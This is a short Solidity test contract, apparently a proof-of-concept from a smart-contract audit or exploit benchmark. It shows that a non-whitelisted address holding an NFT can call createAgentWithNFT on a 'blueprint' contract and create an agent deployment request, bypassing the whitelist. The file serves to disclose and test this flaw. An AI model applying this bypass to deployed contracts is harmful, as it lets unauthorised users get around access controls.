// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        address whitelistedWorker = address(0xB0B);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(whitelistedWorker);
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            projectId,
            "base64Proposal",
            whitelistedWorker,
            "serverURL",
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created"
        );
    }
}
